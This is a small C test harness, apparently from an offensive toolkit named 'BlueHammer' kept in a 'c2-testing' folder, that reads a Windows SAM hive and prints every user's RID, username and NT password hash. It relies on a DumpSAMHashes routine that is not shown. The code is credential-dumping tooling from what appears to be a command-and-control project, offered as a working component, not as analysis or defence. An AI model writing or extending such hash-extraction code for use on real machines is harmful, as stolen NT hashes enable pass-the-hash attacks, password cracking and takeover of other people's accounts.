// Standalone SAM dump test — skips Stages 1-4, goes straight to hash extraction
#include "common.h"
#include "sam.h"

int main(int argc, char* argv[])
{
    const char* samPath = "C:\\Users\\ben\\Desktop\\c2-testing\\SAM_test";

    if (argc > 1) samPath = argv[1];

    printf("[*] BlueHammer SAM Dump Test\n");
    printf("[*] SAM file: %s\n", samPath);
    fflush(stdout);

    if (!InitNtApis()) {
        printf("[-] Failed to init NT APIs\n");
        return 1;
    }

    // Convert path to wide
    WCHAR wszSAMPath[MAX_PATH];
    MultiByteToWideChar(CP_ACP, 0, samPath, -1, wszSAMPath, MAX_PATH);

    SAM_DUMP_RESULT result;
    if (!DumpSAMHashes(wszSAMPath, &result)) {
        printf("[-] SAM dump failed\n");
        return 1;
    }

    printf("\n[+] === Results: %lu users ===\n", result.dwUserCount);
    for (DWORD i = 0; i < result.dwUserCount; i++) {
        SAM_USER_ENTRY* u = &result.Users[i];
        printf("    RID %-6lu %-24S ", u->dwRid, u->wszUsername);
        if (u->bHashValid) {
            for (int j = 0; j < 16; j++) printf("%02X", u->bNTHash[j]);
        } else {
            printf("(no hash)");
        }
        printf("\n");
    }

    return 0;
}
